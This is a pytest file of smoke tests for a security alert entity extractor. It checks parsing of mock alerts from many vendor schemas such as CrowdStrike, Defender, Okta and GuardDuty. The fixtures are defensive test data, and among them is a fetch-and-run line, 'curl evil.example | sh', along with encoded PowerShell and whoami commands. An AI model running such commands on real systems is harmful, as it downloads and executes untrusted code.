"""Smoke tests for the entity extractor. Pure field-walk + regex behavior, no
network and no SDK round-trip — the `@tool` decorator wraps the public coroutine
in an `SdkMcpTool` object, so we test `_extract_entities` directly."""

from __future__ import annotations

import json

from alert_investigator.tools.entity_extraction import _extract_entities


def _by_name(records, name):
    return [r for r in records if r["name"] == name]


def test_ecs_alert_identity_host_process():
    alert = {
        "user": {"name": "j.doe", "email": "j.doe@corp.example"},
        "host": {"name": "WIN-WORKSTATION-01", "os": {"name": "Windows 10"}},
        "process": {
            "name": "powershell.exe",
            "command_line": "powershell -enc QQBB",
            "parent": {"name": "explorer.exe"},
        },
    }
    out = _extract_entities(alert)

    assert _by_name(out["identity"], "username")[0]["value"] == "j.doe"
    assert _by_name(out["identity"], "username")[0]["source_path"] == "user.name"
    assert _by_name(out["identity"], "email")[0]["value"] == "j.doe@corp.example"
    assert _by_name(out["host"], "hostname")[0]["value"] == "WIN-WORKSTATION-01"
    assert _by_name(out["host"], "os")[0]["value"] == "Windows 10"
    assert _by_name(out["process_file"], "process")[0]["value"] == "powershell.exe"
    assert _by_name(out["process_file"], "command_line")[0]["value"] == "powershell -enc QQBB"
    assert _by_name(out["process_file"], "parent_process")[0]["value"] == "explorer.exe"


def test_cloudtrail_principal():
    alert = {
        "userIdentity": {
            "type": "AssumedRole",
            "arn": "arn:aws:sts::123456789012:assumed-role/AdminRole/alice",
            "principalId": "AROA...:alice",
            "accountId": "123456789012",
        },
        "awsRegion": "us-east-1",
    }
    out = _extract_entities(alert)

    arn = _by_name(out["cloud_principal"], "arn")
    assert arn and arn[0]["value"].startswith("arn:aws:sts::")
    assert _by_name(out["cloud_principal"], "account_id")[0]["value"] == "123456789012"
    assert _by_name(out["cloud_principal"], "region")[0]["value"] == "us-east-1"
    assert _by_name(out["cloud_principal"], "principal_type")[0]["value"] == "AssumedRole"


def test_okta_signin_identity():
    alert = {
        "actor": {
            "alternateId": "j.doe@corp.example",
            "displayName": "Jane Doe",
        },
        "sessionId": "trsxyz",
    }
    out = _extract_entities(alert)

    assert _by_name(out["identity"], "upn")[0]["value"] == "j.doe@corp.example"
    assert _by_name(out["identity"], "full_name")[0]["value"] == "Jane Doe"
    assert _by_name(out["identity"], "session_id")[0]["value"] == "trsxyz"


def test_defender_flat_schema_via_leaf_keys():
    alert = {
        "AccountUpn": "svc-deploy@corp.example",
        "DeviceName": "PROD-WEB-03",
        "ProcessCommandLine": "C:\\Windows\\System32\\cmd.exe /c whoami",
        "ParentProcessName": "wmiprvse.exe",
    }
    out = _extract_entities(alert)

    assert _by_name(out["identity"], "upn")[0]["value"] == "svc-deploy@corp.example"
    assert _by_name(out["host"], "hostname")[0]["value"] == "PROD-WEB-03"
    assert _by_name(out["process_file"], "command_line")[0]["value"].startswith("C:\\Windows")
    assert _by_name(out["process_file"], "parent_process")[0]["value"] == "wmiprvse.exe"


def test_service_account_flag_inferred_from_username():
    alert = {"user": {"name": "svc-jenkins-deployer"}}
    out = _extract_entities(alert)

    assert _by_name(out["identity"], "service_account_flag")[0]["value"] == "true"


def test_guest_account_flag_from_user_type():
    alert = {"user": {"name": "alice"}, "userType": "Guest"}
    out = _extract_entities(alert)

    assert _by_name(out["identity"], "guest_account_flag")[0]["value"] == "true"


def test_disabled_account_flag_from_account_enabled_false():
    alert = {"user": {"name": "alice"}, "accountEnabled": False}
    out = _extract_entities(alert)

    assert _by_name(out["identity"], "account_enabled")[0]["value"] == "false"
    assert _by_name(out["identity"], "disabled_account_flag")[0]["value"] == "true"


def test_email_o365_shape():
    alert = {
        "email": {
            "from": {"address": "attacker@evil.example"},
            "to": {"address": "victim@corp.example"},
            "subject": "Invoice overdue",
            "attachments": [{"file": {"name": "invoice.pdf"}}],
        }
    }
    out = _extract_entities(alert)

    assert _by_name(out["email"], "sender")[0]["value"] == "attacker@evil.example"
    assert _by_name(out["email"], "recipient")[0]["value"] == "victim@corp.example"
    assert _by_name(out["email"], "subject")[0]["value"] == "Invoice overdue"
    assert _by_name(out["email"], "attachment_name")[0]["value"] == "invoice.pdf"


def test_freetext_message_regex_fallback():
    alert = {
        "alertId": "abc",
        "message": (
            "User principal admin@corp.example assumed "
            "arn:aws:iam::123456789012:role/Break-Glass; SID was S-1-5-21-1234567890-987654321-111222333-1001."
        ),
    }
    out = _extract_entities(alert)

    assert any(r["value"] == "admin@corp.example" for r in out["identity"])
    assert any(r["name"] == "sid" and r["value"].startswith("S-1-5-21") for r in out["identity"])
    assert any(r["name"] == "arn" and "Break-Glass" in r["value"] for r in out["cloud_principal"])


def test_plain_string_alert_regex_only():
    text = "Pivot via arn:aws:iam::555555555555:user/svc-ci to bucket s3://corp-data."
    out = _extract_entities(text)
    assert any("svc-ci" in r["value"] for r in out["cloud_principal"])


def test_json_string_alert_is_parsed():
    payload = json.dumps({"user": {"name": "alice"}, "host": {"name": "MAC-01"}})
    out = _extract_entities(payload)
    assert _by_name(out["identity"], "username")[0]["value"] == "alice"
    assert _by_name(out["host"], "hostname")[0]["value"] == "MAC-01"


def test_empty_input_returns_structured_empty():
    out = _extract_entities({})
    assert out == {
        "identity": [],
        "host": [],
        "process_file": [],
        "cloud_principal": [],
        "data": [],
        "email": [],
    }


def test_dedupes_same_entity_in_multiple_fields():
    # ECS path and leaf-key path both fire on `user.name` -> only one record.
    alert = {"user": {"name": "alice"}, "username": "alice"}
    out = _extract_entities(alert)
    usernames = _by_name(out["identity"], "username")
    assert len(usernames) == 1


def test_crowdstrike_falcon_edr_flat_schema():
    alert = {
        "UserName": "alice",
        "UserSid": "S-1-5-21-1-2-3-1001",
        "ComputerName": "WIN-LAB-01",
        "MachineDomain": "CORP",
        "ImageFileName": "powershell.exe",
        "CommandLine": "powershell -enc QQBB",
        "ParentImageFileName": "explorer.exe",
        "ParentCommandLine": "C:\\Windows\\explorer.exe",
        "PlatformName": "Windows",
    }
    out = _extract_entities(alert)
    assert _by_name(out["identity"], "username")[0]["value"] == "alice"
    assert _by_name(out["identity"], "sid")[0]["value"].startswith("S-1-5-21")
    assert _by_name(out["identity"], "domain")[0]["value"] == "CORP"
    assert _by_name(out["host"], "hostname")[0]["value"] == "WIN-LAB-01"
    assert _by_name(out["host"], "os")[0]["value"] == "Windows"
    assert _by_name(out["process_file"], "process")[0]["value"] == "powershell.exe"
    assert _by_name(out["process_file"], "parent_process")[0]["value"] == "explorer.exe"
    assert _by_name(out["process_file"], "parent_command_line")[0]["value"].startswith("C:\\Windows")


def test_sentinelone_deep_visibility_nested_user():
    alert = {
        "agentDetectionInfo": {
            "agentComputerName": "MAC-DEV-12",
            "agentOsName": "macOS",
            "agentDomain": "corp.local",
        },
        "threatInfo": {
            "filePath": "/Users/jdoe/Downloads/payload",
            "fileName": "payload",
        },
        "processInfo": {
            "name": "bash",
            "commandLine": "bash -c 'curl evil.example | sh'",
            "parentProcessName": "Terminal",
        },
        "srcProcUser": {"name": "jdoe"},
    }
    out = _extract_entities(alert)
    assert _by_name(out["host"], "hostname")[0]["value"] == "MAC-DEV-12"
    assert _by_name(out["host"], "os")[0]["value"] == "macOS"
    assert _by_name(out["identity"], "domain")[0]["value"] == "corp.local"
    assert _by_name(out["process_file"], "process")[0]["value"] == "bash"
    assert _by_name(out["process_file"], "command_line")[0]["value"].startswith("bash -c")
    assert _by_name(out["process_file"], "parent_process")[0]["value"] == "Terminal"
    assert _by_name(out["process_file"], "file_path")[0]["value"].endswith("/payload")
    # Nested user — verified via suffix-match on `user.name`.
    assert _by_name(out["identity"], "username")[0]["value"] == "jdoe"


def test_defender_mde_initiating_process():
    alert = {
        "AccountUpn": "alice@corp.example",
        "AccountDomain": "CORP",
        "DeviceName": "PROD-WEB-03",
        "InitiatingProcessAccountName": "SYSTEM",
        "InitiatingProcessFileName": "wmiprvse.exe",
        "InitiatingProcessParentFileName": "svchost.exe",
        "InitiatingProcessCommandLine": "wmiprvse.exe -secured",
        "InitiatingProcessFolderPath": "C:\\Windows\\System32",
    }
    out = _extract_entities(alert)
    assert _by_name(out["identity"], "upn")[0]["value"] == "alice@corp.example"
    assert _by_name(out["host"], "hostname")[0]["value"] == "PROD-WEB-03"
    assert _by_name(out["process_file"], "process")[0]["value"] == "wmiprvse.exe"
    assert _by_name(out["process_file"], "parent_process")[0]["value"] == "svchost.exe"
    assert _by_name(out["process_file"], "initiating_user")[0]["value"] == "SYSTEM"


def test_entra_signin_log():
    alert = {
        "userPrincipalName": "alice@corp.onmicrosoft.com",
        "userDisplayName": "Alice Doe",
        "userId": "00000000-aaaa-bbbb-cccc-111111111111",
        "appId": "00000003-0000-0000-c000-000000000000",
        "appDisplayName": "Microsoft Graph",
        "deviceDetail": {
            "displayName": "ALICE-LAPTOP",
            "operatingSystem": "Windows10",
            "deviceId": "abc-123",
        },
        "correlationId": "session-xyz",
        "tenantId": "tenant-1",
    }
    out = _extract_entities(alert)
    assert _by_name(out["identity"], "upn")[0]["value"] == "alice@corp.onmicrosoft.com"
    assert _by_name(out["identity"], "full_name")[0]["value"] == "Alice Doe"
    assert _by_name(out["identity"], "user_id")[0]["value"].startswith("00000000")
    assert _by_name(out["identity"], "application")[0]["value"] == "Microsoft Graph"
    assert _by_name(out["host"], "hostname")[0]["value"] == "ALICE-LAPTOP"
    assert _by_name(out["host"], "os")[0]["value"] == "Windows10"
    assert _by_name(out["identity"], "session_id")[0]["value"] == "session-xyz"
    assert _by_name(out["identity"], "tenant_id")[0]["value"] == "tenant-1"


def test_entra_audit_log_initiated_by_user():
    alert = {
        "initiatedBy": {
            "user": {
                "id": "user-guid",
                "userPrincipalName": "admin@corp.example",
                "displayName": "Admin User",
            }
        },
        "targetResources": [
            {"userPrincipalName": "victim@corp.example", "displayName": "Victim User"}
        ],
    }
    out = _extract_entities(alert)
    upns = [r["value"] for r in _by_name(out["identity"], "upn")]
    assert "admin@corp.example" in upns
    assert "victim@corp.example" in upns


def test_crowdstrike_identity_protection():
    alert = {
        "SourceAccountName": "alice",
        "SourceAccountDomain": "CORP",
        "SourceAccountSid": "S-1-5-21-1-2-3-1001",
        "TargetAccountName": "admin",
        "TargetAccountSid": "S-1-5-21-1-2-3-500",
        "SourceEndpointName": "ALICE-LAPTOP",
        "TargetEndpointName": "DC-01",
        "AzureUserPrincipalName": "alice@corp.example",
    }
    out = _extract_entities(alert)
    usernames = sorted(r["value"] for r in _by_name(out["identity"], "username"))
    assert usernames == ["admin", "alice"]
    sids = sorted(r["value"] for r in _by_name(out["identity"], "sid"))
    assert any(s.endswith("-500") for s in sids)
    hosts = sorted(r["value"] for r in _by_name(out["host"], "hostname"))
    assert hosts == ["ALICE-LAPTOP", "DC-01"]
    assert _by_name(out["identity"], "upn")[0]["value"] == "alice@corp.example"


def test_google_workspace_audit_log():
    alert = {
        "actor": {
            "email": "alice@corp.example",
            "profileId": "1234567890",
        }
    }
    out = _extract_entities(alert)
    assert _by_name(out["identity"], "email")[0]["value"] == "alice@corp.example"
    assert _by_name(out["identity"], "user_id")[0]["value"] == "1234567890"


def test_mimecast_email():
    alert = {
        "senderAddress": "attacker@evil.example",
        "recipientAddress": "victim@corp.example",
        "subjectHeader": "Urgent: invoice",
        "messageId": "<abc@evil.example>",
    }
    out = _extract_entities(alert)
    assert _by_name(out["email"], "sender")[0]["value"] == "attacker@evil.example"
    assert _by_name(out["email"], "recipient")[0]["value"] == "victim@corp.example"
    assert _by_name(out["email"], "subject")[0]["value"] == "Urgent: invoice"
    assert _by_name(out["email"], "message_id")[0]["value"] == "<abc@evil.example>"


def test_proofpoint_email():
    alert = {
        "fromAddress": "attacker@evil.example",
        "headerFrom": "Display Name <attacker@evil.example>",
        "toAddresses": "victim@corp.example",
        "subject": "RE: contract",
        "messageID": "<msg-1@evil.example>",
        "attachments": [{"filename": "doc.pdf"}],
    }
    out = _extract_entities(alert)
    senders = [r["value"] for r in _by_name(out["email"], "sender")]
    assert any("attacker@evil.example" in s for s in senders)
    assert _by_name(out["email"], "recipient")[0]["value"] == "victim@corp.example"
    assert _by_name(out["email"], "attachment_name")[0]["value"] == "doc.pdf"


def test_abnormal_security_email():
    alert = {
        "fromAddress": "attacker@evil.example",
        "recipientAddress": "victim@corp.example",
        "subject": "Wire request",
        "attachmentNames": "invoice.pdf",
    }
    out = _extract_entities(alert)
    assert _by_name(out["email"], "sender")[0]["value"] == "attacker@evil.example"
    assert _by_name(out["email"], "recipient")[0]["value"] == "victim@corp.example"
    assert _by_name(out["email"], "attachment_name")[0]["value"] == "invoice.pdf"


def test_wiz_cloud_issue():
    alert = {
        "entitySnapshot": {
            "cloudPlatform": "AWS",
            "subscriptionId": "123456789012",
            "region": "us-east-1",
            "externalId": "i-0abcdef",
            "type": "VIRTUAL_MACHINE",
            "providerUniqueId": "arn:aws:ec2:us-east-1:123456789012:instance/i-0abcdef",
            "cloudAccount": {"externalId": "123456789012"},
        },
        "principalEntity": {"name": "svc-ci", "externalId": "AIDA..."},
    }
    out = _extract_entities(alert)
    assert _by_name(out["cloud_principal"], "provider")[0]["value"] == "AWS"
    assert _by_name(out["cloud_principal"], "region")[0]["value"] == "us-east-1"
    assert _by_name(out["cloud_principal"], "resource_type")[0]["value"] == "VIRTUAL_MACHINE"
    arns = [r["value"] for r in _by_name(out["cloud_principal"], "arn")]
    assert any("arn:aws:ec2" in a for a in arns)
    principal_ids = [r["value"] for r in _by_name(out["cloud_principal"], "principal_id")]
    assert "i-0abcdef" in principal_ids
    assert _by_name(out["cloud_principal"], "username")[0]["value"] == "svc-ci"


def test_aws_guardduty_finding():
    alert = {
        "AccountId": "111111111111",
        "Region": "us-west-2",
        "Resource": {
            "AccessKeyDetails": {
                "UserName": "DevRole",
                "UserType": "AssumedRole",
                "PrincipalId": "AROA...:session",
                "AccessKeyId": "AKIA...",
            },
            "S3BucketDetails": [
                {"Name": "corp-sensitive", "Arn": "arn:aws:s3:::corp-sensitive"}
            ],
            "InstanceDetails": {"InstanceId": "i-0abcdef"},
        },
    }
    out = _extract_entities(alert)
    assert _by_name(out["cloud_principal"], "account_id")[0]["value"] == "111111111111"
    assert _by_name(out["cloud_principal"], "username")[0]["value"] == "DevRole"
    assert _by_name(out["cloud_principal"], "principal_type")[0]["value"] == "AssumedRole"
    assert _by_name(out["cloud_principal"], "access_key_id")[0]["value"] == "AKIA..."
    assert _by_name(out["cloud_principal"], "instance_id")[0]["value"] == "i-0abcdef"
    assert _by_name(out["data"], "datastore")[0]["value"] == "corp-sensitive"
    arns = [r["value"] for r in _by_name(out["cloud_principal"], "arn")]
    assert any("arn:aws:s3:::corp-sensitive" in a for a in arns)


def test_splunk_cim_notable():
    alert = {
        "user": "alice",
        "src_user": "alice",
        "dest_user": "root",
        "host": "WEB-01",
        "process_name": "sshd",
        "parent_process": "systemd",
        "aws_account_id": "999999999999",
        "aws_region": "eu-west-1",
    }
    out = _extract_entities(alert)
    usernames = sorted({r["value"] for r in _by_name(out["identity"], "username")})
    assert usernames == ["alice", "root"]
    assert _by_name(out["host"], "hostname")[0]["value"] == "WEB-01"
    assert _by_name(out["process_file"], "process")[0]["value"] == "sshd"
    assert _by_name(out["process_file"], "parent_process")[0]["value"] == "systemd"
    assert _by_name(out["cloud_principal"], "account_id")[0]["value"] == "999999999999"
    assert _by_name(out["cloud_principal"], "region")[0]["value"] == "eu-west-1"


def test_microsoft_sentinel_entity_account():
    alert = {
        "Entities": [
            {
                "Type": "account",
                "AccountName": "alice",
                "UPNSuffix": "corp.example",
                "Sid": "S-1-5-21-1-2-3-1001",
            },
            {"Type": "host", "HostName": "PROD-WEB-03"},
        ]
    }
    out = _extract_entities(alert)
    # Suffix-match catches `entities.account.accountname` and `entities.host.hostname`.
    assert _by_name(out["identity"], "username")[0]["value"] == "alice"
    assert _by_name(out["identity"], "domain")[0]["value"] == "corp.example"
    assert _by_name(out["identity"], "sid")[0]["value"].startswith("S-1-5-21")
    assert _by_name(out["host"], "hostname")[0]["value"] == "PROD-WEB-03"


def test_chronicle_udm_event():
    alert = {
        "principal": {
            "user": {
                "userid": "alice@corp.example",
                "email_addresses": "alice@corp.example",
                "user_display_name": "Alice Doe",
            },
            "hostname": "WIN-01",
            "asset": {"hostname": "WIN-01", "asset_id": "asset-guid"},
            "process": {
                "command_line": "powershell -enc QQBB",
                "file": {"full_path": "C:\\Windows\\System32\\powershell.exe"},
            },
        },
        "target": {
            "user": {"userid": "bob"},
            "resource": {"name": "corp-sensitive", "resource_type": "STORAGE_BUCKET"},
        },
    }
    out = _extract_entities(alert)
    usernames = sorted({r["value"] for r in _by_name(out["identity"], "username")})
    assert "alice@corp.example" in usernames
    assert "bob" in usernames
    assert _by_name(out["identity"], "full_name")[0]["value"] == "Alice Doe"
    assert _by_name(out["host"], "hostname")[0]["value"] == "WIN-01"
    assert _by_name(out["process_file"], "command_line")[0]["value"].startswith("powershell")
    assert _by_name(out["data"], "datastore")[0]["value"] == "corp-sensitive"
    assert _by_name(out["data"], "resource_type")[0]["value"] == "STORAGE_BUCKET"


def test_azure_defender_for_cloud_alert():
    alert = {
        "properties": {
            "entities": [
                {"type": "account", "userPrincipalName": "alice@corp.example"},
                {"type": "host", "hostName": "VM-WEB-1"},
            ],
            "resourceIdentifiers": [
                {
                    "type": "AzureResource",
                    "azureResourceId": "/subscriptions/abc/resourceGroups/rg1/providers/Microsoft.Compute/virtualMachines/VM-WEB-1",
                    "subscriptionId": "abc",
                }
            ],
        }
    }
    out = _extract_entities(alert)
    assert _by_name(out["identity"], "upn")[0]["value"] == "alice@corp.example"
    arns = [r["value"] for r in _by_name(out["cloud_principal"], "arn")]
    assert any("Microsoft.Compute/virtualMachines" in a for a in arns)
    assert _by_name(out["cloud_principal"], "subscription_id")[0]["value"] == "abc"


def test_okta_target_user_resolves_to_upn():
    alert = {
        "actor": {"alternateId": "admin@corp.example", "displayName": "Admin"},
        "target": [{"alternateId": "victim@corp.example", "displayName": "Victim"}],
    }
    out = _extract_entities(alert)
    upns = sorted(r["value"] for r in _by_name(out["identity"], "upn"))
    assert upns == ["admin@corp.example", "victim@corp.example"]


def test_list_indices_are_recorded_in_source_path():
    # Use `username` leaf-key (unambiguous, in _LEAF_KEY_MAP) to verify that
    # records emitted from inside a list retain their `[index]` in source_path.
    alert = {"users": [{"username": "alice"}, {"username": "bob"}]}
    out = _extract_entities(alert)
    paths = sorted(r["source_path"] for r in out["identity"] if r["name"] == "username")
    assert paths == ["users[0].username", "users[1].username"]
